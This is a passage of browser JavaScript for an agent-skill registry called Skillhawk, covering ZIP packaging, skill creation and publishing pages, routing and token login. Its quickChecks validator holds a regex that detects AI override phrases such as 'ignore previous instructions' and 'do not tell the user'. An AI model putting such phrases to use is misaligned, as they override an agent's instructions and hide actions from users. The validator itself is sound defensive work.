    [[0, 0x04034b50, 4], [4, 20, 2], [6, 0x0800, 2], [8, 0, 2], [10, 0, 2], [12, 0x21, 2], [14, crc, 4], [18, data.length, 4], [22, data.length, 4], [26, nb.length, 2], [28, 0, 2]]
      .forEach(([o, v, n]) => (n === 4 ? local.setUint32(o, v, true) : local.setUint16(o, v, true)));
    parts.push(new Uint8Array(local.buffer), nb, data);
    const c = new DataView(new ArrayBuffer(46));
    [[0, 0x02014b50, 4], [4, 20, 2], [6, 20, 2], [8, 0x0800, 2], [10, 0, 2], [12, 0, 2], [14, 0x21, 2], [16, crc, 4], [20, data.length, 4], [24, data.length, 4], [28, nb.length, 2], [30, 0, 2], [32, 0, 2], [34, 0, 2], [36, 0, 2], [38, 0, 4], [42, offset, 4]]
      .forEach(([o, v, n]) => (n === 4 ? c.setUint32(o, v, true) : c.setUint16(o, v, true)));
    central.push(new Uint8Array(c.buffer), nb);
    offset += 30 + nb.length + data.length;
  }
  const size = central.reduce((a, b) => a + b.length, 0);
  const end = new DataView(new ArrayBuffer(22));
  const count = Object.keys(files).length;
  [[0, 0x06054b50, 4], [8, count, 2], [10, count, 2], [12, size, 4], [16, offset, 4]].forEach(([o, v, n]) => (n === 4 ? end.setUint32(o, v, true) : end.setUint16(o, v, true)));
  return new Blob([...parts, ...central, new Uint8Array(end.buffer)], { type: 'application/zip' });
}

/** The checks a validator would run, in the browser. */
function quickChecks(md) {
  const out = [];
  const m = /^---\n([\s\S]*?)\n---/.exec(md);
  const desc = m && /description:\s*(.*)/.exec(m[1])?.[1];
  if (!desc || desc.length < 60 || !/use (it |this )?(when|for|before|after)|when (the user|someone|asked)/i.test(desc)) out.push('The description should say when to use the skill, with phrases people type.');
  if (/\bTODO\b/.test(md)) out.push('Replace the TODOs.');
  if (md.split('\n').length > 500) out.push('Long skills cost context on every load; move detail to references/.');
  if (/ignore (all )?(previous|prior) instructions|do not tell the user|--dangerously/i.test(md)) out.push('Remove instructions that override the agent or hide things from the user.');
  return out;
}

async function viewCreate(params) {
  GEN ||= await import('./generators.js');
  const g = GEN.GENERATORS.find((x) => x.id === params.get('g'));
  if (builder.gen !== g?.id) Object.assign(builder, { gen: g?.id || null, answers: {} });
  if (!g) {
    app.innerHTML = h`
      <div class="page-head"><h1>Create a skill</h1><p>Turn what your team already knows into a skill every agent follows. Pick the kind of knowledge, answer a few questions, and download a folder that installs into Claude Code, Codex, Cursor and any AGENTS.md agent. Have an SOP or a wiki page already? Skillhawk Studio fills these in from the document for you.</p></div>
      <div class="gen-grid">${raw(GEN.GENERATORS.map((x) => `<a class="gen-card" href="#/create?g=${x.id}"><h3>${esc(x.title)}</h3><p>${esc(x.summary)}</p><span class="muted">Generator: <code>${x.id}</code></span></a>`).join(''))}</div>
      <div class="steps" style="margin-top:28px">
        <div class="step"><h3>From the command line</h3><p>Fill a generator from your own document, then test and install it.</p>${raw(cmd('npx skillhawk generate decision --from refund-policy.md'))}</div>
      </div>`;
    copyButtons(app);
    return;
  }
  const field = (f) => {
    const v = builder.answers[f.key];
    const val = Array.isArray(v) ? v.join('\n') : v || '';
    const input = f.kind === 'text' ? `<input name="${f.key}" value="${esc(val)}" placeholder="${esc(f.example || '')}">`
      : `<textarea name="${f.key}" rows="${f.kind === 'list' ? 4 : 3}" placeholder="${esc(f.example || (f.kind === 'list' ? 'One per line' : ''))}">${esc(val)}</textarea>`;
    return `<label class="fld"><span>${esc(f.label)}${f.required ? '' : ' <i class="muted">optional</i>'}</span>${f.help ? `<small class="muted">${esc(f.help)}</small>` : ''}${input}</label>`;
  };
  app.innerHTML = h`
    <div class="crumbs"><a href="#/create">Create a skill</a> / ${g.title}</div>
    <div class="page-head"><h1>${g.title}</h1><p>${g.summary}</p></div>
    <div class="builder">
      <form id="bform">${raw(g.fields.map(field).join(''))}</form>
      <div class="bpreview">
        <div class="panel"><h3>Preview</h3><pre class="skillmd" id="bmd"></pre>
          <div id="bnotes"></div>
          <div class="row" style="margin-top:12px"><button class="primary" type="button" id="bzip">Download .zip</button><button type="button" id="bcopy">Copy SKILL.md</button></div>
          <p class="muted" style="font-size:13px;margin:10px 0 0">Unzip into your repo, then <code>npx skillhawk install ./${raw('<span id="bname">skill</span>')} --agent all</code>. Your answers never leave this page.</p>
        </div>
      </div>
    </div>`;
  const update = () => {
    const r = GEN.generate(g.id, builder.answers);
    builder.built = r;
    document.getElementById('bmd').textContent = r.files['SKILL.md'];
    document.getElementById('bname').textContent = r.name;
    const notes = [...r.missing.map((m) => `Still needed: ${m}`), ...quickChecks(r.files['SKILL.md'])];
    if (!r.files['evals/evals.json']) notes.push('Add a real request and the checks a good answer must pass, and it ships with a test.');
    document.getElementById('bnotes').innerHTML = notes.length ? `<ul class="bnotes">${notes.map((n) => `<li>${esc(n)}</li>`).join('')}</ul>` : '<p class="bok">Passes the format checks and ships with a test.</p>';
    document.getElementById('bzip').disabled = r.missing.length > 0;
  };
  document.getElementById('bform').addEventListener('input', (e) => {
    const f = g.fields.find((x) => x.key === e.target.name);
    if (f) builder.answers[f.key] = f.kind === 'list' ? e.target.value.split('\n') : e.target.value;
    update();
  });
  document.getElementById('bzip').addEventListener('click', () => {
    const r = builder.built;
    const files = Object.fromEntries(Object.entries(r.files).map(([k, v]) => [`${r.name}/${k}`, v]));
    const a = document.createElement('a');
    a.href = URL.createObjectURL(zip(files));
    a.download = `${r.name}.zip`;
    a.click();
    setTimeout(() => URL.revokeObjectURL(a.href), 2000);
  });
  document.getElementById('bcopy').addEventListener('click', async (e) => {
    try { await navigator.clipboard.writeText(builder.built.files['SKILL.md']); e.target.textContent = 'Copied'; } catch { e.target.textContent = 'Select and copy'; }
    setTimeout(() => { e.target.textContent = 'Copy SKILL.md'; }, 1400);
  });
  update();
}

function viewPublish() {
  if (STATIC) {
    app.innerHTML = h`<div class="page-head"><h1>Publish a skill</h1><p>This is a read-only demo. Publishing needs a running registry: <code>npx skillhawk serve</code>, or see the README on GitHub.</p></div>${raw(cmd('git clone https://github.com/agentwik-labs/skillhawk && cd skillhawk && npm run dev'))}`;
    copyButtons(app);
    return;
  }
  const canPublish = me.admin || me.scopes?.includes('publish');
  app.innerHTML = h`
    <div class="page-head"><h1>Publish a skill</h1><p>A skill is a folder with a <code>SKILL.md</code> (YAML frontmatter with <code>name</code> and <code>description</code>, then instructions) and optional <code>scripts/</code>, <code>references/</code> and <code>templates/</code>. Add a <code>skill.json</code> for version, category and tags. Versions are immutable: bump <code>version</code> to publish a change.</p></div>
    <div class="steps">
      <div class="step"><h3>From the CLI</h3>${raw(cmd('npx skillhawk new my-skill'))}<p style="margin-top:12px"></p>${raw(cmd('npx skillhawk validate my-skill && npx skillhawk publish my-skill --org acme --visibility private'))}</div>
      <div class="step"><h3>From this page</h3>
        ${raw(canPublish ? h`<p>Choose a skill folder. It is validated by the server and published under <strong>@${me.org || '…'}</strong>.</p>
        <form id="upload" class="row">
          ${raw(me.admin ? '<input name="org" placeholder="org slug" required style="max-width:180px">' : '')}
          <input type="file" name="dir" webkitdirectory multiple required style="max-width:340px">
          <select name="visibility" style="max-width:160px"><option value="">Visibility from skill.json</option><option value="private">Private</option><option value="public">Public</option></select>
          <button class="primary">Publish</button>
        </form><div id="upload-out"></div>` : '<p class="muted">Sign in with a token that has the <code>publish</code> scope to upload from the browser.</p>')}
      </div>
    </div>`;
  const form = document.getElementById('upload');
  if (!form) return;
  form.addEventListener('submit', async (e) => {
    e.preventDefault();
    const out = document.getElementById('upload-out');
    const fd = new FormData(form);
    const list = [...form.dir.files];
    if (!list.length) return;
    const root = list[0].webkitRelativePath.split('/')[0];
    const files = {};
    for (const f of list) {
      const rel = f.webkitRelativePath.slice(root.length + 1);
      if (!rel || rel.split('/').some((p) => p.startsWith('.') || p === 'node_modules' || p === '__pycache__')) continue;
      const buf = new Uint8Array(await f.arrayBuffer());
      let bin = '';
      for (let i = 0; i < buf.length; i += 0x8000) bin += String.fromCharCode(...buf.subarray(i, i + 0x8000));
      files[rel] = btoa(bin);
    }
    try {
      const r = await api(`/api/skills/@${me.admin ? fd.get('org') : me.org}`, { method: 'POST', body: { files, visibility: fd.get('visibility') || undefined } });
      out.innerHTML = `<div class="notice">Published <a href="#/skill/${esc(r.id)}">${esc(r.id)}@${esc(r.latest)}</a> (${esc(r.visibility)}).${r.warnings?.length ? `<br>Warnings: ${r.warnings.map(esc).join('; ')}` : ''}</div>`;
    } catch (err) { out.innerHTML = `<p class="error" role="alert">${esc(err.message)}</p>`; }
  });
}

// ---- router ------------------------------------------------------------------

async function route() {
  const hash = location.hash.slice(1) || '/';
  const [pathPart, query = ''] = hash.split('?');
  const params = new URLSearchParams(query);
  const want = (pathPart === '/' || pathPart === '') && params.get('s');
  if (want === 'teams') { location.hash = '#/teams'; return; } // old links: teams moved to its own inquiry page
  // Old section links from before the home page was shortened.
  if (['protect', 'vault'].includes(want)) { location.hash = '#/teams'; return; }
  if (want === 'library') { location.hash = '#/browse'; return; }
  // Typed or shared paths that are really pages or home sections.
  if (pathPart === '/pricing') { location.replace('pricing/'); return; }
  if (['/checks', '/proof', '/cost'].includes(pathPart)) { location.hash = `#/?s=${pathPart.slice(1)}`; return; }
  const ALIAS = { watch: 'pilot', 'su-hero': 'pilot', 'reserve-watch': 'pilot', proof: 'cost', build: 'checks', check: 'checks', improve: 'checks', save: 'checks' };
  if (want && app.querySelector('[data-home]')) { document.getElementById(ALIAS[want] || want)?.scrollIntoView({ behavior: matchMedia('(prefers-reduced-motion: reduce)').matches ? 'auto' : 'smooth' }); return; }
  document.querySelectorAll('.top nav a').forEach((a) => {
    const target = a.getAttribute('href').slice(1);
    a.classList.toggle('on', target === '/' ? pathPart === '/' : target === '/browse' ? pathPart.startsWith('/browse') || pathPart.startsWith('/skill') : pathPart.startsWith(target));
  });
  document.body.classList.remove('is-landing');
  try {
    let m;
    if ((m = /^\/skill\/(@[a-z0-9-]+\/[a-z0-9-]+)(?:\/file\/(.+))?$/.exec(pathPart))) await viewSkill(m[1], m[2] && decodeURIComponent(m[2]));
    else if (pathPart === '/orgs') await viewOrgs();
    else if ((m = /^\/orgs\/([a-z0-9-]+)$/.exec(pathPart))) await viewOrg(m[1]);
    else if (pathPart === '/connect') viewConnect();
    else if (pathPart === '/publish') viewPublish();
    else if (pathPart === '/teams') viewTeams(params);
    else if (pathPart === '/create') await viewCreate(params);
    else if (pathPart === '/examples') await viewExamples(params);
    else if (pathPart === '/browse') await viewBrowse(params);
    else { await viewShowcase(); if (pathPart !== '/' && pathPart !== '') history.replaceState(null, '', '#/'); }
    document.body.classList.toggle('is-landing', !!app.querySelector('[data-home], [data-landing]'));
    document.title = `${document.querySelector('main h1')?.textContent?.slice(0, 60) || 'Skillhawk'} · Skillhawk`;
    if (pathPart === '/') document.title = 'Skillhawk';
  } catch (e) {
    app.innerHTML = h`<div class="empty"><strong>${e.status === 404 ? 'Not found' : 'Something went wrong'}</strong><p>${e.message}</p>${raw(e.status === 404 && me.anonymous ? '<p>If this is a private skill, sign in with your org token.</p>' : '')}<p><a href="#/">Back to all skills</a></p></div>`;
  }
  if (want) document.getElementById(ALIAS[want] || want)?.scrollIntoView();
  else if (!location.hash.includes('/file/')) window.scrollTo(0, 0);
}

document.getElementById('auth').addEventListener('click', async () => {
  if (!me.anonymous) {
    token = null;
    store.set('skillyard.token', null);
    await refreshMe();
    return route();
  }
  document.getElementById('login-error').textContent = '';
  document.getElementById('login').showModal();
});

document.getElementById('login').addEventListener('close', async (e) => {
  const dlg = e.target;
  if (dlg.returnValue !== 'ok') return;
  const value = document.getElementById('token-input').value.trim();
  const prev = token;
  token = value;
  try {
    const who = await api('/api/whoami');
    if (who.anonymous) throw new Error('token not recognized');
    store.set('skillyard.token', value);
    document.getElementById('token-input').value = '';
    await refreshMe();
    route();
  } catch (err) {
    token = prev;
    document.getElementById('login-error').textContent = err.status === 401 ? 'That token is not valid for this registry.' : err.message;
    dlg.returnValue = '';
    dlg.showModal();
  }
});

if (!STATIC) document.getElementById('studio-link')?.remove();
if (STATIC) {
  document.querySelector('#login .muted').innerHTML = 'This is a static demo with two fictional companies. Type <code>acme</code> or <code>northwind</code> to see their private skills.';
  document.getElementById('token-input').placeholder = 'acme';
}
window.addEventListener('hashchange', route);
refreshMe().then(route);
